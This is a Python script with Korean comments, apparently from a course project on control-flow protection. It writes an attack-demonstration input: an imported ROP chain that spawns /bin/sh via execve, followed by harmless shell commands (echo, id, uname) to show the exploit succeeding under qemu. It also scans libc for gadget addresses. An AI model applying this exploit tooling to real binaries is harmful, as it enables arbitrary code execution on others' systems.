#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
make_attack_demo.py — 공격 성공 시연용 입력 생성  [레인: collect / 담당: 안세진]

이슈 #13 체크리스트 4번(조교 공통 지적): 보호가 없을 때 공격이 실제로 성공하는
장면. f2-violation 의 ROP 체인(execve "/bin/sh")에 이어, 셸이 같은 stdin 에서
읽어 실행할 명령을 붙인다. 추적 없이 qemu 로 그냥 실행하면(collect/run_attack.sh)
execve 가 진짜 /bin/sh 를 띄우고, 붙인 명령이 셸에서 돌아 공격 성공이 드러난다.

구성: [f2-violation 페이로드 240B] + "\n echo ===PWNED===; id; ... \n"
  - 페이로드는 make_f2_violation.build_payload 를 그대로 재사용(동일 체인).
  - 셸 명령은 공격 성공을 눈으로 확인할 수 있는 무해한 것(echo, id, uname).

주의:
  - 이 입력은 '시연용'이다. gdb 수집(run.sh)에 쓰면 수집기가 execve 에서 멈춰
    셸 명령은 트레이스에 안 남는다. 추적 없는 run_attack.sh 로 실행한다.
  - 실제 피해를 주는 명령은 넣지 않는다(파일 삭제·네트워크 등 금지).

사용 (리포 루트에서):
  python3 collect/make_attack_demo.py --scan --out collect/inputs/attack-demo.txt
"""
import argparse
import sys
from pathlib import Path

try:
    from make_f2_violation import (
        BARE_RET,
        LIBC_BASE,
        POP_RAX_RET,
        POP_RDI_RET,
        POP_RSI_RET,
        SYSCALL_SITE,
        build_payload,
        scan_libc,
    )
except ImportError:
    sys.stderr.write("make_f2_violation.py 를 같은 폴더(collect/)에 두세요.\n")
    raise

# 셸이 실행할 무해한 확인 명령. 공격 성공을 눈으로 보이게 한다.
SHELL_CMDS = (
    b"\n"
    b"echo '=== PWNED BY ROP: shell is running ==='\n"
    b"id\n"
    b"uname -a\n"
    b"echo '=== end of attacker commands ==='\n"
    b"exit\n"
)


def main(argv=None):
    ap = argparse.ArgumentParser(description="공격 성공 시연용 입력 생성")
    ap.add_argument("--out", default="collect/inputs/attack-demo.txt")
    ap.add_argument("--scan", action="store_true",
                    help="sysroot libc 에서 gadget 주소 직접 스캔(권장)")
    ap.add_argument("--sysroot-libc",
                    default="target/sysroot/lib/x86_64-linux-gnu/libc.so.6")
    ap.add_argument("--libc-base", default=hex(LIBC_BASE))
    args = ap.parse_args(argv)

    if args.scan:
        base = int(args.libc_base, 16)
        g = scan_libc(Path(args.sysroot_libc), base)
        addrs = {"pop_rdi": g["pop_rdi"], "pop_rsi": g["pop_rsi"],
                 "pop_rax": g["pop_rax"], "ret": g["ret"],
                 "syscall_site": g["syscall_site"]}
    else:
        addrs = {"pop_rdi": POP_RDI_RET, "pop_rsi": POP_RSI_RET,
                 "pop_rax": POP_RAX_RET, "ret": BARE_RET,
                 "syscall_site": SYSCALL_SITE}

    payload = build_payload(addrs)       # f2-violation 과 동일 체인
    data = payload + SHELL_CMDS
    out = Path(args.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_bytes(data)

    print(f"[make_attack_demo] wrote {out} ({len(data)} bytes)")
    print(f"  ROP 페이로드  : {len(payload)} bytes (f2-violation 과 동일, execve /bin/sh)")
    print(f"  셸 명령       : {len(SHELL_CMDS)} bytes (echo·id·uname)")
    print("  실행: collect/run_attack.sh attack-demo (추적 없이 qemu 로 실행)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
